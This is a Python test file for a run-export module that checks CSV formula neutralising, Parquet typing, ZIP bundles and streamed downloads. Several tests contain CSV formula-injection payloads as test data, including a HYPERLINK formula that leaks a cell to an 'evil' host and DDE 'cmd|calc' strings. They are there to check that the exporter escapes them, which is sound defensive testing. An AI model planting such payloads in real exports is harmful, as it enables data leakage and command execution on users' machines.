"""Exports: CSV/JSONL/Parquet/ZIP of runs (formula neutralising, odd values, deduped runs, streamed and
buffered output) and download names."""

from __future__ import annotations

import asyncio
import csv
import io
import json
import zipfile
from typing import Any

import pyarrow.parquet as pq

from vaelqairn.export.exporters import csv_text, flat_columns, flatten, to_csv, to_jsonl, to_parquet
from vaelqairn.models import Result

from .conftest import Api

OPENAI = {"base_url": "http://mock/v1", "model": "mock-1"}


def test_csv_neutralises_spreadsheet_formulas():
    rows = [
        {"output_text": '=HYPERLINK("http://evil/?"&A1,"x")', "n": -3, "s": "-0.5"},
        {"output_text": "@SUM(1+1)", "n": 2, "s": "+cmd|' /C calc'!A0"},
        {"output_text": "plain", "n": None, "s": "\t=1"},
    ]
    text = to_csv(rows).decode("utf-8-sig")
    parsed = list(csv.DictReader(io.StringIO(text)))
    assert parsed[0]["output_text"].startswith("'=")
    assert parsed[1]["output_text"].startswith("'@") and parsed[1]["s"].startswith("'+")
    assert parsed[2]["s"].startswith("'\t")
    assert parsed[0]["n"] == "-3" and parsed[0]["s"] == "-0.5"  # numbers stay numbers
    assert parsed[2]["output_text"] == "plain"


def test_jsonl_of_empty_run_is_empty():
    assert to_jsonl([]) == b""


def test_csv_treats_formula_like_column_names_as_text():
    data = to_csv([{"=1+1": 2, "name": "Summary"}]).decode("utf-8-sig")
    assert list(csv.reader(io.StringIO(data))) == [["'=1+1", "name"], ["2", "Summary"]]


def test_parquet_handles_mixed_and_oversized_values():
    rows = [
        flatten({"id": 1, "extra": {"big": 2**70, "mixed": 1}, "meta": {"m": True}}),
        flatten({"id": 2, "extra": {"big": 5, "mixed": "x"}, "meta": {"m": 0.5}}),
    ]
    table = pq.read_table(io.BytesIO(to_parquet(rows)))
    assert table.num_rows == 2
    assert table.column("extra.big").to_pylist() == [str(2**70), "5"]
    empty = pq.read_table(io.BytesIO(to_parquet([])))
    assert empty.num_rows == 0 and "output_text" in empty.column_names


def test_parquet_preserves_large_integers_in_mixed_numeric_columns():
    values = [2**53 + 1, 10**400, 1.5, None]
    table = pq.read_table(io.BytesIO(to_parquet([{"value": v} for v in values])))
    assert table.column("value").to_pylist() == [str(2**53 + 1), str(10**400), "1.5", None]
    table = pq.read_table(io.BytesIO(to_parquet([{"value": 1}, {"value": 1.5}])))
    assert table.column("value").to_pylist() == [1.0, 1.5]


def test_parquet_types_base_columns_a_run_left_empty():
    """A run without errors, streaming or annotations has no value in those columns; they were written
    with Arrow's ``null`` type, so the same column had another type in the next run's export."""
    row = flatten({"id": 1, "seq": 1, "input_text": "hi", "output_text": None, "extra": {"note": None}})
    schema = pq.read_table(io.BytesIO(to_parquet([row]))).schema
    types = {name: str(schema.field(name).type) for name in schema.names}
    assert types["error"] == types["output_text"] == types["annotation_note"] == "string"
    assert types["http_status"] == types["tokens_in"] == "int64" and types["ttft_ms"] == "double"
    assert types["extra.note"] == "null"  # a module's own column: its type is not known


async def test_export_many_dedupes_runs(api: Api):
    t = await api.target("mock", {"latency_ms": 1, "jitter_ms": 0})
    ps = await api.prompt_set(["a"])
    run = await api.run("batch", t["id"], ps["id"])
    z = await api.client.post("/api/runs/export", json={"run_ids": [run["id"], run["id"]]})
    zf = zipfile.ZipFile(io.BytesIO(z.content))
    names = zf.namelist()
    assert len(names) == len(set(names))
    assert len(json.loads(zf.read("manifest.json"))["runs"]) == 1


async def test_non_latin1_names_download(api: Api):
    t = await api.target("mock", {"latency_ms": 1, "jitter_ms": 0})
    ps = await api.prompt_set(["a"], name="测试集")
    run = await api.run("batch", t["id"], ps["id"], name="测试 run")
    for fmt in ("csv", "jsonl", "json", "summary"):
        r = await api.client.get(f"/api/runs/{run['id']}/export", params={"format": fmt})
        assert r.status_code == 200, (fmt, r.status_code)
        assert "filename*=UTF-8''" in r.headers["content-disposition"]
    r = await api.client.get(f"/api/prompt-sets/{ps['id']}/export", params={"format": "json"})
    assert r.status_code == 200
    p = await api.post("/api/projects", {"name": "项目"})
    for fmt in ("md", "zip"):
        r = await api.client.get(f"/api/projects/{p['id']}/report", params={"format": fmt})
        assert r.status_code == 200, fmt


async def test_streamed_csv_and_jsonl_match_the_buffered_exporters(api: Api):
    t = await api.target("openai_chat", {**OPENAI, "temperature": 0})
    ps = await api.prompt_set(["What is {{word}}?", "=1+1"])
    run = await api.run("batch", t["id"], ps["id"], variables={"word": ["a", "b"]}, params={"repetitions": 2})
    results = (await api.get(f"/api/runs/{run['id']}/results", full="true"))["items"]
    r = await api.client.get(f"/api/runs/{run['id']}/export", params={"format": "csv"})
    assert r.content == to_csv([flatten(x) for x in results])
    rows = list(csv.DictReader(io.StringIO(r.content.decode("utf-8-sig"))))
    assert len(rows) == 6 and any(row["input_text"] == "'=1+1" for row in rows)
    r = await api.client.get(f"/api/runs/{run['id']}/export", params={"format": "jsonl"})
    lines = [json.loads(line) for line in r.text.splitlines()]
    assert [x["id"] for x in lines] == [x["id"] for x in results] and lines[0]["request"]
    missing = await api.client.get("/api/runs/nope/export", params={"format": "csv"})
    assert missing.status_code == 404


async def test_zip_exports_check_runs_first_and_carry_every_result(api: Api):
    t = await api.target("mock", {"latency_ms": 1, "jitter_ms": 0})
    ps = await api.prompt_set([f"p{i}" for i in range(12)])
    run = await api.run("batch", t["id"], ps["id"])
    r = await api.client.post("/api/runs/export", json={"run_ids": [run["id"], "nope"]})
    assert r.status_code == 404 and "nope" in r.json()["detail"]
    p = await api.post("/api/projects", {"name": "P"})
    await api.post(f"/api/projects/{p['id']}/runs", {"run_ids": [run["id"]]})
    z = await api.client.get(f"/api/projects/{p['id']}/report", params={"format": "zip", "results": "none"})
    zf = zipfile.ZipFile(io.BytesIO(z.content))
    lines = zf.read(f"data/runs/{run['id']}/results.jsonl").decode().splitlines()
    assert len(lines) == 12 and "response_raw" in json.loads(lines[0])  # full results, not the sample
    assert "12 recorded exchanges" in zf.read("report.html").decode()
    assert json.loads(zf.read("data/manifest.json"))["runs"][0]["results"] == 12


def test_csv_cells_neutralise_every_owasp_formula_start():
    from vaelqairn.export.exporters import csv_cell

    for text in ("=1+1", "+A1", "@SUM(A1)", "\tx", "\rx", "\nx", "＝1+1", "＋1", "－1", "＠SUM(A1)"):
        assert csv_cell(text) == "'" + text, repr(text)
    assert csv_cell("-12.5") == "-12.5" and csv_cell("plain") == "plain"


async def test_run_csv_export_stops_at_the_results_present_when_it_started(api: Api, monkeypatch):
    from vaelqairn.api import runs as runs_api

    t = await api.target("openai_chat", OPENAI)
    run = await api.run("batch", t["id"], (await api.prompt_set(["one", "two"]))["id"])
    original = runs_api._result_batches
    calls = 0

    async def batches(st: Any, stmt: Any):
        nonlocal calls
        calls += 1
        async for part in original(st, stmt):
            yield part
        if calls == 1:  # between the header pass and the row pass a new result arrives
            async with st.db.write() as s:
                s.add(Result(run_id=run["id"], input_text="late", outcome="ok", meta={"late_key": 1}))

    monkeypatch.setattr(runs_api, "_result_batches", batches)
    exported = await api.get(f"/api/runs/{run['id']}/export", format="csv")
    rows = list(csv.DictReader(io.StringIO(exported.text.lstrip("﻿"))))
    assert len(rows) == 2 and all(r["input_text"] != "late" for r in rows)


async def test_an_aborted_download_interrupts_no_database_read(api: Api, caplog):
    t = await api.target("mock", {"latency_ms": 0, "jitter_ms": 0})
    run = await api.run("batch", t["id"], (await api.prompt_set(["one", "two"]))["id"])
    scope = {
        "type": "http",
        "asgi": {"version": "3.0", "spec_version": "2.3"},
        "http_version": "1.1",
        "method": "GET",
        "scheme": "http",
        "path": f"/api/runs/{run['id']}/export",
        "raw_path": f"/api/runs/{run['id']}/export".encode(),
        "query_string": b"format=csv",
        "root_path": "",
        "headers": [(b"host", b"127.0.0.1:8321")],
        "client": ("127.0.0.1", 50000),
        "server": ("127.0.0.1", 8321),
    }

    async def abort_after(ticks: int) -> list[bytes]:
        started, asked, body = asyncio.Event(), False, []

        async def receive() -> dict[str, Any]:
            nonlocal asked
            if not asked:
                asked = True
                return {"type": "http.request", "body": b"", "more_body": False}
            await started.wait()
            for _ in range(ticks):
                await asyncio.sleep(0)
            return {"type": "http.disconnect"}

        async def send(message: Any) -> None:
            started.set()
            body.append(message.get("body", b""))

        await api.app(scope, receive, send)
        return body

    for ticks in range(0, 60, 3):
        await abort_after(ticks)
    assert b"one" in b"".join(await abort_after(100_000))  # the client that waits gets everything
    assert not [r.getMessage() for r in caplog.records if r.levelname == "ERROR"]


async def test_the_streamed_json_bundle_is_the_dumped_bundle(api: Api):
    t = await api.target("mock", {"latency_ms": 0, "jitter_ms": 0, "mode": "echo"})
    ps = await api.prompt_set(["line\u2028separator", "two\nlines"])
    run = await api.run("batch", t["id"], ps["id"])
    text = (await api.client.get(f"/api/runs/{run['id']}/export", params={"format": "json"})).text
    bundle = json.loads(text)
    assert [r["output_text"] for r in bundle["results"]] == ["line\u2028separator", "two\nlines"]
    assert text == json.dumps(bundle, ensure_ascii=False, indent=2)


async def test_the_run_list_names_the_prompt_set(api: Api):
    t = await api.target("mock", {"latency_ms": 0, "jitter_ms": 0})
    ps = await api.prompt_set(["a"], name="Listed Set")
    await api.run("batch", t["id"], ps["id"])
    assert (await api.get("/api/runs"))["items"][0]["prompt_set_name"] == "Listed Set"


def test_csv_guards_formulas_a_semicolon_spreadsheet_would_split_off():
    """German Excel splits a comma file at ``;`` and runs a part that starts like a formula."""
    text = csv_text(
        [{"a": "plain;=2+3;end", "b": "first\n@SUM(A1)", "c": "x;-cmd|' /C calc'!A0", "d": "a;b\n- item;-5"}],
        ["a", "b", "c", "d"],
    )
    assert "plain;'=2+3;end" in text
    assert "first\n'@SUM(A1)" in text
    assert "x;'-cmd|" in text
    assert "a;b\n- item;-5" in text


async def test_project_zip_says_what_is_in_it(api: Api):
    project = await api.post("/api/projects", {"name": "Zipped"})
    res = await api.client.get(f"/api/projects/{project['id']}/report", params={"format": "zip"})
    assert res.status_code == 200
    with zipfile.ZipFile(io.BytesIO(res.content)) as zf:
        text = zf.read("README.txt").decode("utf-8")
        assert "report.html" in text and "data/" in text
        assert "_No runs are in the report._" in zf.read("report.md").decode("utf-8")


def test_csv_headers_are_unique_when_results_repeat_a_metadata_key():
    """Runs are streamed with the columns collected up front; a key named like a base column stays apart."""
    results = [
        {"id": i, "outcome": "ok", "meta": {"outcome": "x"}, "extra": {"outcome": "y"}} for i in (1, 2)
    ]
    cols = flat_columns(results, prefix=["run_name"])
    assert len(cols) == len(set(cols))
    assert {"outcome", "meta.outcome", "extra.outcome"} <= set(cols)
    header = next(csv.reader(io.StringIO(csv_text([flatten(r) for r in results], cols, header=True))))
    assert header == cols


def test_parquet_column_types_for_mixed_and_boolean_values():
    """Values of different kinds become text as they are; Arrow left alone would read ``True`` among
    decimals as 1.0."""
    rows = [{"mixed": 1, "flag": True, "ratio": 1.5}, {"mixed": "two", "flag": False, "ratio": True}]
    table = pq.read_table(io.BytesIO(to_parquet([*rows, {"mixed": None, "flag": None, "ratio": None}])))
    assert str(table.schema.field("mixed").type) == "string"
    assert table.column("mixed").to_pylist() == ["1", "two", None]
    assert str(table.schema.field("flag").type) == "bool"
    assert table.column("flag").to_pylist() == [True, False, None]
    assert table.column("ratio").to_pylist() == ["1.5", "True", None]


async def test_export_many_combines_the_results_of_every_run(api: Api):
    t = await api.target("mock", {"latency_ms": 1, "jitter_ms": 0})
    first = await api.run("batch", t["id"], (await api.prompt_set(["a", "b"]))["id"], name="First")
    second = await api.run("batch", t["id"], (await api.prompt_set(["c"], name="Other"))["id"], name="Second")
    z = await api.client.post("/api/runs/export", json={"run_ids": [first["id"], second["id"]]})
    zf = zipfile.ZipFile(io.BytesIO(z.content))
    counted = {r["name"]: r["results"] for r in json.loads(zf.read("manifest.json"))["runs"]}
    assert counted == {"First": 2, "Second": 1}
    rows = list(csv.DictReader(io.StringIO(zf.read("results.csv").decode("utf-8-sig"))))
    table = pq.read_table(io.BytesIO(zf.read("results.parquet")))
    assert len(rows) == table.num_rows == sum(counted.values())
    expected = [("First", "batch", t["name"], "a"), ("First", "batch", t["name"], "b")]
    expected.append(("Second", "batch", t["name"], "c"))
    columns = ("run_name", "module", "target", "input_text")
    assert sorted(tuple(r[c] for c in columns) for r in rows) == expected
    assert sorted(tuple(r[c] for c in columns) for r in table.to_pylist()) == expected


def test_prompt_set_csv_gives_back_text_with_guarded_formulas_inside():
    from vaelqairn.prompts.io import _cell, _uncell

    for text in ["a;=2+3", "a;'=2+3", "'a\n@x", "=x;=y", "'-alert(1)-'", "x;-cmd|calc", "plain"]:
        assert _uncell(_cell(text)) == text, repr(text)
    assert _cell("a;=2+3") == "a;'=2+3"


def test_token_estimate_counts_east_asian_characters_one_each():
    from vaelqairn.util import estimate_tokens

    assert estimate_tokens("abcdefgh") == 2
    assert estimate_tokens("こんにちは世界") == 7
    assert estimate_tokens("안녕 hello") == 4
